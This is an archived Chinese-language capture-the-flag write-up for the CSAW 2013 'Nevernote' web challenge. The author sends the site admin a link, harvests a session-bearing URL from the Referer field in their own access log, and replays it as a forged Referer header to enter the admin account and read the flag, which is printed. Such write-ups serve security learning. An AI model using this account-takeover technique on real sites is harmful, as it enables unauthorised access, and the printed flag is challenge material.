---
title: CSAW CTF Qualification Round 2013 Web 200 Nevernote
author: hackfun
blog_name: Hackfun
blog_url: https://hackfun.org/
source_url: https://hackfun.org/2016/08/19/CSAW-CTF-Qualification-Round-2013--Web-200-Nevernote
published_at: '2016-08-19'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- ctf
- web
- referer
- nevernote
summary: '#0X00-题目0X00 题目 来自网站http://128.238.66.214 [http://128.238.66.214]的管理员Nevernote Admin [nevernoteadmin@nevernote.com][2]
  发往邮箱challenger@ctf.isis.poly.edu [challen...'
license: 版权归原作者所有
content_hash: sha256:1e7e75d41d58ace5d79a86150f388d9492a0aec0f52ac1df166f099dff3f3609
---

> **原文标题**：CSAW CTF Qualification Round 2013 Web 200 Nevernote
> **作者 / 博客**：hackfun（[Hackfun](https://hackfun.org/)）
> **原文链接**：<https://hackfun.org/2016/08/19/CSAW-CTF-Qualification-Round-2013--Web-200-Nevernote>
> **发布日期**：2016-08-19 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 0x00 题目

> 来自网站<http://128.238.66.214>的管理员Nevernote Admin[[nevernoteadmin@nevernote.com][2]](mailto:[nevernoteadmin@nevernote.com][2])
> 发往邮箱[[email protected]](/cdn-cgi/l/email-protection#afccc7cec3c3cac1c8caddefccdbc981c6dcc6dc81dfc0c3d681cacbda)
> 时间:2013年9月19日 星期四 15:05
> 主题:求助
>
> 亲爱的小伙伴:
> 邪恶的黑客已经控制了我的Nevernote网站服务器并且锁定了我的管理帐户是我不能登入，我正在尝试恢复访问，你有没有办法登入我的帐户帮我把notes保存下来吗？虽说网站的安全性较高，但是对于你应该没有问题，我看好你，加油！
> …………………………………………………………………………………………………………………………谢谢，Nevernote网站管理员

## 0x01 解题

访问网站后出现一个登陆界面:

![CSAW CTF Qualification Round 2013 Web 200 Nevernote login.png](https://www.hackfun.org/usr/uploads/2016/08/925421122.png)

注册后登陆后，浏览网站所有页面后发现有两个基本功能：

> 1.可以在不同用户互发消息
> 2.用户可以进行笔记创建编辑等

最开始以为是针对这两个功能进行突破，不过搞了好久并没有什么收获，不过发现了一个值得注意的地方，不管进行什么操作，总会加上一堆长hash值且hash值一直不变，后来给了提示:Nevernote管理员会检查链接，于是便想到了。

我们通过发送消息的功能给admin发送一个链接(比如自己的博客地址)，然后管理员就会收消息访问链接，于是我们查看博客的访问日志中的来源记录：

```
128.238.66.214 - - [21/Sep/2013:16:07:29 +0400] "GET / HTTP/1.1" 200 28060 "http://128.238.66.214/viewmessage.php?enc=zhc5qxq0UHeCENSowZ4i83LOuwP2xOeusmD%2BMwnG5JGRoG7ROrUWg%2BhIAMgqJJqefNt15FII51eu1op1W9yMjKq9Yrhn%2BkI0wt09sVMnqrMflOeyWwwb2MNBFxGPKRTM%2FSziEOtH1mZmVH%2Fh9Vu%2Bc3ipeAXjkFMpilOSpUPCD4Q%3D" "Mozilla/5.0 (compatible; MSIE 10.0; Windows NT 6.1; WOW64; Trident/6.0)"
```

于是构造请求，在Header里加入:

```
Referer:http://128.238.66.214/viewmessage.php?enc=zhc5qxq0UHeCENSowZ4i83LOuwP2xOeusmD%2BMwnG5JGRoG7ROrUWg%2BhIAMgqJJqefNt15FII51eu1op1W9yMjKq9Yrhn%2BkI0wt09sVMnqrMflOeyWwwb2MNBFxGPKRTM%2FSziEOtH1mZmVH%2Fh9Vu%2Bc3ipeAXjkFMpilOSpUPCD4Q%3D
```

成功登入，然后看到key的note，打开得到flag：

![CSAW CTF Qualification Round 2013 Web 200 Nevernote key.png](https://www.hackfun.org/usr/uploads/2016/08/663842805.png)

```
key{akjdsf98LolCats234lkas0!#@%23Ferrari134545!@#250saDucati9dfL$Jdc09234lkjasf}
```
